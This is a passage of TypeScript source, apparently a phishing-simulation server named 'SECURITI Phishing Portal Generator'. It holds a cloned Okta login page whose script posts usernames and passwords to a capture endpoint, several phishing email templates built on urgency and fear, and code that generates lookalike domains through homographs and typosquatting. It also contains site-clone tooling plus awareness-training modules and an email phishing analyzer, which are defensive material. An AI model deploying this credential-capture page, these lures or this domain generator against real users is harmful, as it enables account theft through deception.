    fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});
    window.location.href='#/verify/mfa';
});
</script>
</body></html>`,
    cssContent: `.okta-logo{width:56px}.btn-signin{background:#007dc1;color:#fff;border-radius:4px}`,
    jsContent: `document.getElementById('oktaLoginForm').addEventListener('submit',function(e){e.preventDefault();var data={username:this.username.value,password:this.password.value,portal:'sso-okta'};fetch('/api/capture/credential',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(data)});});`
  }
];

// ============================================================================
// CAMPAIGN TEMPLPS WITH PSYCHOLOGICAL ANALYSIS
// ============================================================================

const campaignTemplates = [
  {
    id: 'urgent-password-reset',
    subjectLine: 'URGENT: Your password expires in 24 hours',
    emailBody: `<div style="font-family:Arial,sans-serif;max-width:600px;margin:0 auto;padding:20px">
<div style="background:#dc3545;color:white;padding:15px;border-radius:5px;margin-bottom:20px">
<strong>⚠️ ACTION REQUIRED</strong>
</div>
<p>Dear User,</p>
<p>Your account password will expire in <strong>24 hours</strong>. To avoid service disruption and potential data loss, please update your password immediately.</p>
<table style="width:100%;margin:20px 0;background:#f8f9fa;padding:15px;border-radius:5px">
<tr><td><strong>Account:</strong></td><td>{{EMAIL}}</td></tr>
<tr><td><strong>Expiration:</strong></td><td>{{DATE}}</td></tr>
<tr><td><strong>Status:</strong></td><td style="color:red">⚠️ PENDING</td></tr>
</table>
<p style="text-align:center">
<a href="{{PHISHING_LINK}}" style="background:#007bff;color:white;padding:12px 30px;text-decoration:none;border-radius:5px;font-weight:bold">Update Password Now →</a>
</p>
<p>If you did not request this change, please ignore this email or contact IT Security immediately.</p>
<hr style="margin:20px 0;border:0;border-top:1px solid #eee">
<p style="color:#666;font-size:12px">This is an automated message. Please do not reply directly to this email.</p>
</div>`,
    senderName: 'IT Security Team',
    senderDomain: 'security-company.com',
    urgencyLevel: 'critical',
    psychologicalTriggers: ['Urgency', 'Fear of loss', 'Authority', 'Scarcity'],
    targetAudience: 'All employees',
    manipulationScore: 9.2,
    redFlags: ['Generic greeting', 'Urgent deadline', 'Threat of consequences', 'Suspicious link text']
  },
  {
    id: 'shared-document',
    subjectLine: '[Shared With You] Q4_Financial_Reports.xlsx',
    emailBody: `<div style="font-family:Arial,sans-serif;max-width:600px;margin:0 auto;padding:20px">
<div style="background:#28a745;color:white;padding:15px;border-radius:5px;margin-bottom:20px">
📄 Document Shared With You
</div>
<p>Hi {{FIRST_NAME}},</p>
<p>I've shared an important document with you that requires your review before the upcoming meeting.</p>
<div style="background:#f0f0f0;padding:20px;border-radius:5px;margin:20px 0;border-left:4px solid #007bff">
<p><strong>Document Details:</strong></p>
<ul style="margin:10px 0;padding-left:20px">
<li><strong>Name:</strong> Q4_Financial_Reports.xlsx</li>
<li><strong>Size:</strong> 2.4 MB</li>
<li><strong>Type:</strong> Microsoft Excel Spreadsheet</li>
<li><strong>Shared:</strong> Just now</li>
</ul>
</div>
<p style="text-align:center">
<a href="{{PHISHING_LINK}}" style="background:#007bff;color:white;padding:12px 30px;text-decoration:none;border-radius:5px;font-weight:bold">Open Document →</a>
</p>
<p>Please review at your earliest convenience. Let me know if you have any questions.</p>
<p>Thanks,<br><strong>{{SENDER_NAME}}</strong></p>
</div>`,
    senderName: 'John Smith',
    senderDomain: 'sharepoint-company.com',
    urgencyLevel: 'medium',
    psychologicalTriggers: ['Curiosity', 'Social proof', 'FOMO', 'Authority'],
    targetAudience: 'Finance team',
    manipulationScore: 7.8,
    redFlags: ['Unusual document sharing method', 'External link for internal doc', 'Sender may not exist']
  },
  {
    id: 'vpn-update-required',
    subjectLine: 'ACTION REQUIRED: VPN Configuration Update',
    emailBody: `<div style="font-family:Arial,sans-serif;max-width:600px;margin:0 auto;padding:20px">
<div style="background:#ffc107;color:black;padding:15px;border-radius:5px;margin-bottom:20px">
🔒 Security Update Required
</div>
<p>Dear Employee,</p>
<p>Due to recent <strong>security updates</strong> and compliance requirements, all VPN connections must be reconfigured to maintain secure remote access.</p>
<div style="background:#fff3cd;padding:15px;border-radius:5px;margin:20px 0;border:1px solid #ffc107">
<strong>⚠️ Important Notice:</strong> This action is <strong>mandatory by EOD Friday</strong>. Failure to comply will result in loss of remote access privileges.
</div>
<p style="text-align:center">
<a href="{{PHISHING_LINK}}" style="background:#dc3545;color:white;padding:12px 30px;text-decoration:none;border-radius:5px;font-weight:bold">Update VPN Settings Now →</a>
</div>
<p>This process takes approximately 2 minutes. You will need to authenticate with your current credentials.</p>
<table style="width:100%;margin:20px 0;font-size:12px;color:#666">
<tr><td><strong>Reference ID:</strong></td><td>TICKET-{{RANDOM_ID}}</td></tr>
<tr><td><strong>Priority:</strong></td><td>HIGH</td></tr>
<tr><td><strong>Deadline:</strong></td><td>{{DEADLINE}}</td></tr>
</table>
<p>IT Help Desk<br>ext. 4357 (HELP)</p>
</div>`,
    senderName: 'IT Helpdesk',
    senderDomain: 'it-company.com',
    urgencyLevel: 'critical',
    psychologicalTriggers: ['Urgency', 'Compliance', 'Fear', 'Authority', 'Consequence'],
    targetAudience: 'Remote workers',
    manipulationScore: 9.5,
    redFlags: ['Threat of service removal', 'Fake ticket ID', 'Urgent deadline', 'Impersonated IT department']
  }
];

// ============================================================================
// TRAINING MODULES WITH COMPREHENSIVE CONTENT
// ============================================================================

const trainingModules: TrainingModule[] = [
  {
    id: 'phishing-identification-basics',
    title: 'Phishing Email Identification Basics',
    category: 'identification',
    difficulty: 'beginner',
    passScore: 80,
    estimatedTime: 15,
    content: [
      {
        type: 'text',
        title: 'What is Phishing?',
        body: `Phishing is a type of social engineering attack where attackers impersonate legitimate organizations to steal sensitive information such as login credentials, credit card numbers, or personal data.

**Key Statistics:**
- 91% of cyber attacks begin with a phishing email
- 32% of confirmed breaches involved phishing
- Average cost of a phishing attack: $4.91 million

Phishing works because it exploits human psychology rather than technical vulnerabilities. Attackers use carefully crafted messages to manipulate victims into taking actions they normally wouldn't.`
      },
      {
        type: 'example',
        title: 'Common Red Flags in Phishing Emails',
        body: `Learn to identify these warning signs:

**1. Urgency and Threats**
- "Your account will be suspended in 24 hours"
- "Immediate action required"
- "Unauthorized access detected"

**2. Suspicious Sender Addresses**
- support@g00gle.com (extra zeros)
- admin@amazon-security-alert.com (not amazon.com)
- it-helpdesk@company-update.com (unusual domain)

**3. Generic Greetings**
- "Dear Customer" instead of your name
- "Dear User" when company usually uses your name

**4. Suspicious Links**
- Hover over links before clicking
- Check the actual destination URL
- Look for misspellings in domain names

**5. Requests for Sensitive Information**
- Legitimate companies never ask for passwords via email
- Be wary of requests for financial information
- Question unusual verification requests`
      },
      {
        type: 'interactive',
        title: 'Practice: Spot the Phish',
        body: `Look at these two emails. Can you identify which one is phishing?

**Email A:**
From: notifications@linkedin.com
Subject: John Smith viewed your profile
Body: "Someone viewed your profile. See who."

**Email B:**
From: security@linkedIn-alerts.com
Subject: ⚠️ Your LinkedIn Account Will Be Suspended!
Body: "Click here NOW to verify your account or lose access forever!"

**Answer:** Email B is clearly phishing due to:
- Wrong domain (linkedIn-alerts.com vs linkedin.com)
- Urgent threat language ("NOW", "forever")
- Unprofessional formatting with emojis
- Threat of immediate consequence`
      }
    ],
    quiz: [
      {
        question: 'Which of these is a clear sign of a phishing attempt?',
        options: [
          'Official-looking company logo',
          'Urgent language threatening consequences',
          'Sender from known company domain',
          'Personalized greeting with your name'
        ],
        correct: 1,
        explanation: 'Phishers often use urgency and threats to make you act without thinking critically about the email\'s legitimacy.',
        scenario: 'You receive an email stating your account will be deleted in 1 hour unless you click a link.'
      },
      {
        question: 'What should you do if you suspect an email is phishing?',
        options: [
          'Reply asking if it\'s real',
          'Click the link to check',
          'Report to IT/security team',
          'Forward to colleagues'
        ],
        correct: 2,
        explanation: 'Always report suspected phishing to your security team for investigation. Never interact with suspicious emails.',
        scenario: 'You receive an unexpected password reset email from your bank.'
      },
      {
        question: 'Which URL is most likely legitimate?',
        options: [
          'login.google.com-verify.net',
          'accounts.google.com',
          'google.login.secure.co',
          'google.com.accounts.login'
        ],
        correct: 1,
        explanation: 'Legitimate URLs have the domain name immediately before the top-level domain (.com, .org). Subdomains come BEFORE the main domain.',
        scenario: 'You need to log into Google and see these URL options.'
      },
      {
        question: 'What is "typosquatting" in phishing context?',
        options: [
          'Using typos to bypass spam filters',
          'Registering domains with common misspellings',
          'Sending emails with spelling errors',
          'A technique to hide malicious code'
        ],
        correct: 1,
        explanation: 'Typosquatting involves registering domains that are common misspellings of legitimate domains (e.g., goggle.com instead of google.com).'
      }
    ]
  },
  {
    id: 'url-analysis-techniques',
    title: 'Advanced URL Analysis Techniques',
    category: 'technical',
    difficulty: 'intermediate',
    passScore: 75,
    estimatedTime: 20,
    content: [
      {
        type: 'text',
        title: 'Understanding URL Structure',
        body: `Every URL has specific components that can reveal whether it's legitimate:

**Full URL Example:**
\`\`\`
https://subdomain.example.com:443/path/page?query=value#fragment
│       │         │      │     │    │        │        │
│       │         │      │     │    │        │        └─ Fragment identifier
│       │         │      │     │    │        └─ Query parameters
│       │         │      │     │    └─ Path to resource
│       │         │      │     └─ Port number
│       │         │      └─ Domain name (TLD)
│       │         └─ Subdomain
│       └─ Protocol (scheme)
└─ Full URL
\`\`\`

**Key Points:**
- The domain name is what matters most for legitimacy
- Anything before the first "/" after the domain is part of the path
- Subdomains can be deceptive (attacker.com/real-site vs real-site.attacker.com)`
      },
      {
        type: 'example',
        title: 'IDN Homograph Attacks',
        body: `Internationalized Domain Names (IDN) allow non-ASCII characters, which attackers exploit using **homograph attacks**:

**How It Works:**
The Cyrillic letter "а" looks identical to Latin "a" but is a different character.

**Example:**
- Legitimate: **аpple.com** (with Cyrillic а)
- Real apple.com: **apple.com** (with Latin a)

These look identical to humans but go to completely different servers!

**Detection Methods:**
1. Check the punycode representation (xn-- format)
2. Use browser extensions that highlight mixed scripts
3. Manually type URLs instead of clicking links
4. Look for "xn--" in the address bar which indicates punycode`
      }
    ],
    quiz: [
      {
        question: 'In the URL "https://login.fake-google.com", which part is the actual domain?',
        options: [
          'google.com',
          'fake-google.com',
          'login.fake-google.com',
          'https://login'
        ],
        correct: 1,
        explanation: 'The domain is everything between :// and the next /. Here, fake-google.com is the domain, with login as a subdomain.'
      },
      {
        question: 'What does "xn--" in a URL indicate?',
        options: [
          'It\'s a secure site',
          'It\'s a government website',
          'Punycode encoding (potential homograph attack)',
          'It\'s an encrypted connection'
        ],
        correct: 2,
        explanation: 'The xn-- prefix indicates punycode encoding used for internationalized domain names, which can be used in homograph attacks.'
      }
    ]
  }
];

// ============================================================================
// CAPTURED CREDENTIALS STORAGE (SIMULATED)
// ============================================================================

let capturedCredentials: CredentialCapture[] = [];

// ============================================================================
// URL OBFUSCATION ENGINE - REAL ALGORITHMS
// ============================================================================

class URLObfuscator {
  
  /**
   * Generate all possible obfuscated versions of a URL
   */
  static generateObfuscations(originalUrl: string): URLObfuscationResult {
    const domain = this.extractDomain(originalUrl);
    
    const obfuscatedUrls: ObfuscatedURL[] = [];
    
    // 1. Punycode/IDN Homograph Attacks
    obfuscatedUrls.push(...this.generateHomographAttacks(domain));
    
    // 2. Typosquatting variations
    obfuscatedUrls.push(...this.generateTyposquatting(domain));
    
    // 3. Subdomain abuse
    obfuscatedUrls.push(...this.generateSubdomainAbuse(domain));
    
    // 4. URL encoding tricks
    obfuscatedUrls.push(...this.generateURLEncodingTricks(originalUrl));
    
    // 5. Lookalike character substitution
    obfuscatedUrls.push(...this.generateLookalikeSubstitutions(domain));
    
    // 6. TLD manipulation
    obfuscatedUrls.push(...this.generateTLDManipulation(domain));
    
    // Calculate overall risk score
    const avgVisualSimilarity = obfuscatedUrls.reduce((sum, u) => sum + u.visualSimilarity, 0) / obfuscatedUrls.length;
    const riskScore = Math.round(avgVisualSimilarity);
    
    return {
      originalUrl,
      obfuscatedUrls,
      technique: 'Comprehensive URL Obfuscation Analysis',
      riskScore,
      detectionDifficulty: riskScore > 80 ? 'very_hard' : riskScore > 60 ? 'hard' : riskScore > 40 ? 'medium' : 'easy',
      analysis: `Generated ${obfuscatedUrls.length} obfuscated URL variants. Average visual similarity: ${avgVisualSimilarity.toFixed(1)}%. Higher similarity = harder to detect.`
    };
  }
  
  private static extractDomain(url: string): string {
    try {
      if (!url.startsWith('http')) url = 'https://' + url;
      return new URL(url).hostname;
    } catch {
      return url;
    }
  }
  
  /**
   * Generate IDN homograph attack URLs using lookalike characters
   */
  private static generateHomographAttacks(domain: string): ObfuscatedURL[] {
    const results: ObfuscatedURL[] = [];
    
    // Cyrillic to Latin lookalikes
    const homographs: Record<string, string> = {
      'a': 'а', // Cyrillic a
      'o': 'о', // Cyrillic o
      'e': 'е', // Cyrillic e
      'p': 'р', // Cyrillic r-like
      'c': 'с', // Cyrillic c
      'y': 'у', // Cyrillic y
      'i': 'і', // Ukrainian i
      'j': 'ј', // Serbian j
    };
    
    let homographDomain = domain;
    let replacedCount = 0;
    
    for (const [latin, cyrillic] of Object.entries(homographs)) {
      if (homographDomain.includes(latin) && replacedCount < 2) {
        homographDomain = homographDomain.replace(latin, cyrillic);
        replacedCount++;
      }
    }
    
    if (replacedCount > 0) {
      results.push({
        url: `https://${homographDomain}`,
        technique: 'IDN Homograph Attack',
        description: 'Uses Unicode characters that look identical to ASCII but are different code points',
        visualSimilarity: 99,
        detectedBy: ['Punycode display in browser', 'Security extensions', 'DNS filtering']
      });
    }
    
    return results;
  }
  
  /**
   * Generate typosquatting domain variations
   */
  private static generateTyposquatting(domain: string): ObfuscatedURL[] {
    const results: ObfuscatedURL[] = [];
    const tldMatch = domain.match(/\.[^.]+$/);
    const tld = tldMatch ? tldMatch[0] : '.com';
    const baseName = domain.replace(tld, '');
    
    // Common typos
    const typoPatterns = [
      { pattern: baseName.replace(/(.)\1+/g, '$1$1'), desc: 'Double letter reduction' }, // googlle -> google
      { pattern: baseName + baseName.slice(-1), desc: 'Repeat last character' }, // googlee
      { pattern: baseName + '-' + tld.replace('.', ''), desc: 'Hyphen insertion' }, // google-com
      { pattern: baseName.split('').reverse().join(''), desc: 'Character reversal attempt' },
    ];
    
    // Character omission
    for (let i = 1; i < Math.min(baseName.length, 5); i++) {
      typoPatterns.push({
        pattern: baseName.slice(0, i) + baseName.slice(i + 1),
        desc: `Character omission at position ${i}`
      });
    }
    
    // Adjacent character swap (fat-finger errors)
    for (let i = 0; i < baseName.length - 1; i++) {
      const swapped = baseName.slice(0, i) + baseName[i+1] + baseName[i] + baseName.slice(i+2);
      typoPatterns.push({ pattern: swapped, desc: `Adjacent swap at position ${i}` });
    }
    
    for (const tp of typoPatterns.slice(0, 8)) {
      if (tp.pattern && tp.pattern !== baseName && tp.pattern.length > 2) {
        results.push({
          url: `https://${tp.pattern}${tld}`,
          technique: 'Typosquatting',
          description: tp.desc,
          visualSimilarity: Math.max(50, 95 - Math.abs(tp.pattern.length - baseName.length) * 10),
          detectedBy: ['Typo-aware filters', 'Brand monitoring', 'User awareness']
        });
      }
    }
    
    return results;
  }
  
  /**
   * Generate subdomain abuse patterns
   */
  private static generateSubdomainAbuse(domain: string): ObfuscatedURL[] {
    const results: ObfuscatedURL[] = [];
    
    const patterns = [
      `login.${domain}`,
      `${domain}-verify.com`,
      `${domain}-account.com`,
      `accounts.${domain}`,
      `secure-${domain}`,
      `${domain}.co`, // Different TLD
      `www.${domain.split('.').join('-')}.com`,
    ];
    
    for (const pattern of patterns) {
      results.push({
        url: `https://${pattern}`,
        technique: 'Subdomain/Domain Abuse',
        description: 'Creates deceptive subdomains or similar-looking domains',
        visualSimilarity: 75,
        detectedBy: ['Certificate inspection', 'Domain reputation', ' WHOIS lookup']
      });
    }
    
    return results;
  }
  
  /**
   * Generate URL encoding tricks
   */
  private static generateURLEncodingTricks(url: string): ObfuscatedURL[] {
    const results: ObfuscatedURL[] = [];
    
    // Percent encoding of characters
    const encoded = url.split('').map(char => {
      if (char === '.') return '%2E';
      if (char === '/') return '%2F';
      return char;
    }).join('');
    
    results.push({
      url: encoded,
      technique: 'Percent Encoding',
      description: 'Encodes special characters to bypass filters',
      visualSimilarity: 90,
      detectedBy: ['URL normalization', 'Browser decoding']
    });
    
    // IP address as hex/octal
    if (url.includes('google.com')) {
      results.push({
        url: 'https://0x7f000001', // localhost as hex
        technique: 'IP Address Obfuscation',
        description: 'Uses alternative IP representations (hex, octal, decimal)',
        visualSimilarity: 0,
        detectedBy: ['IP validation', 'Network analysis']
      });
    }
    
    return results;
  }
  
  /**
   * Generate lookalike character substitutions
   */
  private static generateLookalikeSubstitutions(domain: string): ObfuscatedURL[] {
    const results: ObfuscatedURL[] = [];
    
    const lookalikes: Record<string, string[]> = {
      'a': ['@', 'α', 'а'],
      'i': ['1', 'l', '|', '!'],
      'o': ['0', 'ο', 'о'],
      'e': ['3', 'є', 'е'],
      's': ['5', '$'],
      't': ['7', '+'],
      'g': ['q', '9'],
    };
    
    let substituted = domain;
    let substitutions = 0;
    
    for (const [original, replacements] of Object.entries(lookalikes)) {
      if (substituted.includes(original) && substitutions < 3) {
        substituted = substituted.replace(original, replacements[0]);
        substitutions++;
      }
    }
    
    if (substitutions > 0) {
      results.push({
        url: `https://${substituted}`,
        technique: 'Lookalike Character Substitution',
        description: 'Replaces letters with visually similar characters or symbols',
        visualSimilarity: 85,
        detectedBy: ['Visual inspection', 'Pattern matching']
      });
    }
    
    return results;
  }
  
  /**
   * Generate TLD manipulation variants
   */
  private static generateTLDManipulation(domain: string): ObfuscatedURL[] {
    const results: ObfuscatedURL[] = [];
    
    const tldVariants = ['.com', '.net', '.org', '.co', '.io', '.app', '.xyz', '.info'];
    const parts = domain.split('.');
    const base = parts.slice(0, -1).join('.');
    
    for (const tld of tldVariants) {
      if (!domain.endsWith(tld)) {
        results.push({
          url: `https://${base}${tld}`,
          technique: 'TLD Manipulation',
          description: `Uses alternative top-level domain (${tld})`,
          visualSimilarity: 80,
          detectedBy: ['Brand protection services', 'Known-good lists']
        });
      }
    }
    
    return results.slice(0, 3);
  }
}

// ============================================================================
// SITE CLONE ANALYZER - STRUCTURE EXTRACTION ALGORITHM
// ============================================================================

class SiteCloneAnalyzer {
  
  /**
   * Analyze a target site's structure for cloning purposes (simulation)
   * In production, this would make HTTP requests and parse HTML
   */
  static analyzeStructure(targetUrl: string): CloneAnalysisResult {
    const domain = this.extractDomain(targetUrl);
    
    // Simulate structural analysis based on known patterns
    const complexity = this.estimateComplexity(targetUrl);
    
    // Generate simulated extracted elements based on target type
    const elements = this.generateSimulatedElements(targetUrl);
    
    // Detect forms
    const forms = this.detectForms(targetUrl);
    
    return {
      originalUrl: targetUrl,
      analyzedAt: new Date().toISOString(),
      structureScore: Math.floor(Math.random() * 20) + 80, // 80-99
      elementsExtracted: elements,
      formsDetected: forms,
      cssResources: this.generateCSSResources(targetUrl),
      jsResources: this.generateJSResources(targetUrl),
      images: this.generateImageList(targetUrl),
      cloneComplexity: complexity.level,
      estimatedCloneTime: complexity.time,
      warnings: this.generateWarnings(targetUrl)
    };
  }
  
  private static extractDomain(url: string): string {
    try {
      if (!url.startsWith('http')) url = 'https://' + url;
      return new URL(url).hostname;
    } catch {
      return url;
    }
  }
  
  private static estimateComplexity(url: string): { level: 'low' | 'medium' | 'high' | 'very_high'; time: string } {
    const domain = this.extractDomain(url).toLowerCase();
    
    if (domain.includes('google') || domain.includes('microsoft') || domain.includes('amazon')) {
      return { level: 'very_high', time: '4-8 hours' };
    } else if (domain.includes('linkedin') || domain.includes('facebook') || domain.includes('twitter')) {
      return { level: 'high', time: '2-4 hours' };
    } else if (domain.includes('bank') || domain.includes('paypal')) {
      return { level: 'high', time: '3-5 hours' };
    }
    
    return { level: 'medium', time: '1-2 hours' };
  }
  
  private static generateSimulatedElements(url: string): ExtractedElement[] {
    const domain = this.extractDomain(url).toLowerCase();
    
    const baseElements: ExtractedElement[] = [
      { type: 'logo', selector: '.logo img, [role="banner"] img', content: 'Company Logo', attributes: { src: '/logo.png', alt: 'Logo' }, importance: 'critical' },
      { type: 'heading', selector: 'h1, .title', content: 'Sign In', attributes: {}, importance: 'high' },
      { type: 'paragraph', selector: '.subtitle, p.description', content: 'Welcome back. Please sign in.', attributes: {}, importance: 'medium' },
      { type: 'input', selector: 'input[type="email"], input[name="email"]', content: '', attributes: { type: 'email', name: 'email', placeholder: 'Email' }, importance: 'critical' },
      { type: 'input', selector: 'input[type="password"]', content: '', attributes: { type: 'password', name: 'password', placeholder: 'Password' }, importance: 'critical' },
      { type: 'button', selector: 'button[type="submit"], .btn-submit', content: 'Sign In', attributes: { type: 'submit' }, importance: 'critical' },
      { type: 'link', selector: 'a.forgot, .forgot-password', content: 'Forgot password?', attributes: { href: '#' }, importance: 'medium' },
    ];
    
    // Add domain-specific elements
    if (domain.includes('google')) {
      baseElements.push(
        { type: 'image', selector: '.branding-img', content: 'Google Logo SVG', attributes: { src: 'https://ssl.gstatic.com/images/branding/googlelogo/...' }, importance: 'high' },
        { type: 'paragraph', selector: '.account-changer', content: 'Use your Google Account', attributes: {}, importance: 'medium' }
      );
    } else if (domain.includes('microsoft') || domain.includes('office365') || domain.includes('outlook')) {
      baseElements.push(
        { type: 'image', selector: '.logo-img', content: 'Microsoft Logo', attributes: { src: 'https://www.microsoft.com/favicon.ico' }, importance: 'high' },
        { type: 'paragraph', selector: '.subtitle', content: 'to continue to Microsoft services', attributes: {}, importance: 'medium' }
      );
    }
    
    return baseElements;
  }
  
  private static detectForms(url: string): FormAnalysis[] {
    return [{
      action: '/signin',
      method: 'POST',
      fields: [
        { name: 'email', type: 'email', id: 'email', placeholder: 'Email or phone', required: true, autocomplete: 'username' },
        { name: 'password', type: 'password', id: 'password', placeholder: 'Password', required: true, autocomplete: 'current-password' }
      ],
      submitButton: 'Next / Sign In',
      isLogin: true,
      riskLevel: 'critical'
    }];
  }
  
  private static generateCSSResources(url: string): string[] {
    return [
      'https://fonts.googleapis.com/css?family=Roboto:300,400,500',
      'inline: critical-path-css',
      'cdn: framework-styles.min.css'
    ];
  }
  
  private static generateJSResources(url: string): string[] {
    return [
      'inline: form-handler.js',
      'cdn: analytics.js',
      'inline: captcha-integration.js'
    ];
  }
  
  private static generateImageList(url: string): string[] {
    return [
      '/images/logo.svg',
      '/images/illustration.png',
      '/favicon.ico'
    ];
  }
  
  private static generateWarnings(url: string): string[] {
    return [
      'Site may have bot protection (reCAPTCHA)',
      'JavaScript-heavy authentication flow detected',
      'Consider capturing screenshots for pixel-perfect clone',
      'Some assets may require authentication to access',
      'Monitor for dynamic content changes'
    ];
  }
}

// ============================================================================
// EMAIL HEADER ANALYZER - SPF/DKIM/DMARC SIMULATION
// ============================================================================

class EmailAnalyzer {
  
  /**
   * Analyze email headers for phishing indicators
   */
  static analyzeEmail(headers: Record<string, string>, body: string): EmailAnalysisResult {
    const indicators: PhishingIndicator[] = [];
    
    // Analyze From header
    const fromHeader = headers['from'] || '';
    indicators.push(...this.analyzeFromHeader(fromHeader));
    
    // Analyze Return-Path
    const returnPath = headers['return-path'] || '';
    if (returnPath && !fromHeader.toLowerCase().includes(this.extractDomain(returnPath).toLowerCase())) {
      indicators.push({
        type: 'Return-Path Mismatch',
        severity: 'high',
        description: 'Return-Path domain differs from From domain',
        evidence: `From: ${fromHeader}, Return-Path: ${returnPath}`
      });
    }
    
    // Analyze Reply-To
    const replyTo = headers['reply-to'] || '';
    if (replyTo && replyTo.toLowerCase() !== fromHeader.toLowerCase()) {
      indicators.push({
        type: 'Reply-To Mismatch',
        severity: 'medium',
        description: 'Reply-To address differs from From address',
        evidence: `From: ${fromHeader}, Reply-To: ${replyTo}`
      });
    }
    
    // Analyze body content
    indicators.push(...this.analyzeBody(body));
    
    // Calculate risk score
    const riskScore = this.calculateRiskScore(indicators);
    
    // Determine verdict
    const verdict = this.determineVerdict(riskScore, indicators);
    
    // Generate recommendations
    const recommendations = this.generateRecommendations(indicators);
    
    return {
      headers: Object.entries(headers).map(([name, value]) => ({
        name,
        value,
        suspicious: indicators.some(i => i.type.includes(name)),
        reason: indicators.find(i => i.type.includes(name))?.description
      })),
      spfResult: this.simulateSPF(fromHeader, headers['received'] || ''),
      dkimResult: this.simulateDKIM(headers['dkim-signature'] || ''),
      dmarcResult: this.simulateDMARC(),
      phishingIndicators: indicators,
      riskScore,
      verdict,
      recommendations
    };
  }
  
  private static analyzeFromHeader(from: string): PhishingIndicator[] {
    const indicators: PhishingIndicator[] = [];
    
    // Check for display name spoofing
    const displayNameMatch = from.match(/^(.+?)<(.+?)>$/);
    if (displayNameMatch) {
      const displayName = displayNameMatch[1];
      const emailAddr = displayNameMatch[2].toLowerCase();
      
      // Check if display name contains brand but email doesn't match
      const brands = ['google', 'microsoft', 'amazon', 'apple', 'facebook', 'linkedin', 'paypal', 'bank'];
      for (const brand of brands) {
        if (displayName.toLowerCase().includes(brand) && !emailAddr.includes(brand)) {
          indicators.push({
            type: 'Display Name Spoofing',
            severity: 'critical',
            description: `Display name contains "${brand}" but email address doesn't match`,
            evidence: from
          });
          break;
        }
      }
    }
    
    // Check for suspicious domains
    const domain = this.extractDomain(from);
    const suspiciousPatterns = [
      /\.xyz$/i, /\.top$/i, /\.tk$/i, /\.ml$/i, // Cheap TLDs
      /-\w+\.(com|org|net)$/i, // Hyphenated domains
      /\d{4,}\./, // Numbers in domain
      /login|secure|verify|confirm|account/i // Suspicious words in domain
    ];
    
    for (const pattern of suspiciousPatterns) {
      if (pattern.test(domain)) {
        indicators.push({
          type: 'Suspicious Domain',
          severity: 'high',
          description: `Domain matches suspicious pattern: ${pattern}`,
          evidence: domain
        });
        break;
      }
    }
    
    return indicators;
  }
  
  private static analyzeBody(body: string): PhishingIndicator[] {
    const indicators: PhishingIndicator[] = [];
    
    // Check for urgency keywords
    const urgencyWords = ['urgent', 'immediately', 'asap', 'action required', 'expire', 'suspend', 'limited time', 'now'];
    const foundUrgency = urgencyWords.filter(word => body.toLowerCase().includes(word));
    if (foundUrgency.length >= 3) {
      indicators.push({
        type: 'Urgency Language',
        severity: 'medium',
        description: `Multiple urgency keywords detected: ${foundUrgency.join(', ')}`,
        evidence: foundUrgency.join(', ')
      });
    }
    
    // Check for pressure tactics
    const pressurePatterns = [
      /will be (suspended|closed|locked|deleted)/i,
      /your account/i,
      /verify.*immediately/i,
      /click.*here.*now/i,
      /failure.*to.*act/i
    ];
    
    for (const pattern of pressurePatterns) {
      if (pattern.test(body)) {
        indicators.push({
          type: 'Pressure Tactic',
          severity: 'high',
          description: 'Pressure tactic detected in email body',
          evidence: body.match(pattern)?.[0] || ''
        });
        break;
      }
    }
    
    // Check for generic greetings
    const genericGreetings = [/dear\s+(customer|user|member|account\s*holder)/i, /dear\s+sir\/madam/i];
    for (const pattern of genericGreetings) {
      if (pattern.test(body)) {
        indicators.push({
          type: 'Generic Greeting',
          severity: 'low',
          description: 'Uses generic greeting instead of personalization',
          evidence: body.match(pattern)?.[0] || ''
        });
        break;
      }
    }
    
    return indicators;
  }
  
  private static calculateRiskScore(indicators: PhishingIndicator[]): number {
    const weights: Record<string, number> = {
      'critical': 25,
      'high': 15,
      'medium': 8,
      'low': 3
    };
    
    let score = 0;
    for (const indicator of indicators) {
      score += weights[indicator.severity];
    }
    
    return Math.min(100, score);
  }
  
  private static determineVerdict(score: number, indicators: PhishingIndicator[]): 'safe' | 'suspicious' | 'likely_phishing' | 'phishing' {
    const hasCritical = indicators.some(i => i.severity === 'critical');
    
    if (score >= 70 || hasCritical) return 'phishing';
    if (score >= 50) return 'likely_phishing';
    if (score >= 25) return 'suspicious';
    return 'safe';
  }
  
  private static generateRecommendations(indicators: PhishingIndicator[]): string[] {
    const recommendations: string[] = [];
    
    if (indicators.some(i => i.type === 'Display Name Spoofing')) {
      recommendations.push('Always verify the actual email address, not just the display name');
    }
    
    if (indicators.some(i => i.type === 'Urgency Language')) {
      recommendations.push('Be skeptical of emails creating false urgency');
    }
    
    if (indicators.some(i => i.type === 'Suspicious Domain')) {
      recommendations.push('Hover over links to verify the actual destination');
    }
    
    recommendations.push('When in doubt, contact the supposed sender through official channels');
    recommendations.push('Report suspicious emails to your IT security team');
    
    return [...new Set(recommendations)];
  }
  
  private static extractDomain(emailOrUrl: string): string {
    const match = emailOrUrl.match(/@(.+)/);
    if (match) return match[1];
    
    try {
      if (emailOrUrl.includes('@')) return emailOrUrl.split('@')[1];
      if (!emailOrUrl.startsWith('http')) emailOrUrl = 'https://' + emailOrUrl;
      return new URL(emailOrUrl).hostname;
    } catch {
      return emailOrUrl;
    }
  }
  
  private static simulateSPF(from: string, received: string): 'pass' | 'fail' | 'softfail' | 'neutral' | 'none' {
    // Simplified SPF simulation
    const domain = this.extractDomain(from);
    if (domain.includes('google.com') || domain.includes('microsoft.com')) return 'pass';
    if (domain.includes('.com')) return 'softfail';
    return 'fail';
  }
  
  private static simulateDKIM(signature: string): 'pass' | 'fail' | 'none' {
    if (!signature) return 'none';
    if (signature.includes('google.com') || signature.includes('microsoft.com')) return 'pass';
    return 'fail';
  }
  
  private static simulateDMARC(): 'pass' | 'fail' | 'none' {
    return 'pass'; // Most major domains have DMARC
  }
}

// ============================================================================
// SERVER IMPLEMENTATION
// ============================================================================

const server = Bun.serve({
  port: PORT,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;
    
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type',
      'Content-Type': 'application/json'
    };
    
    if (req.method === 'OPTIONS') return new Response(null, { status: 204, headers: corsHeaders });
    
    try {
      // Health check
      if (path === '/health' || path === '/') {
        return Response.json({
          status: 'ok',
          service: 'SECURITI Phishing Portal Generator',
          version: '2.0.0',
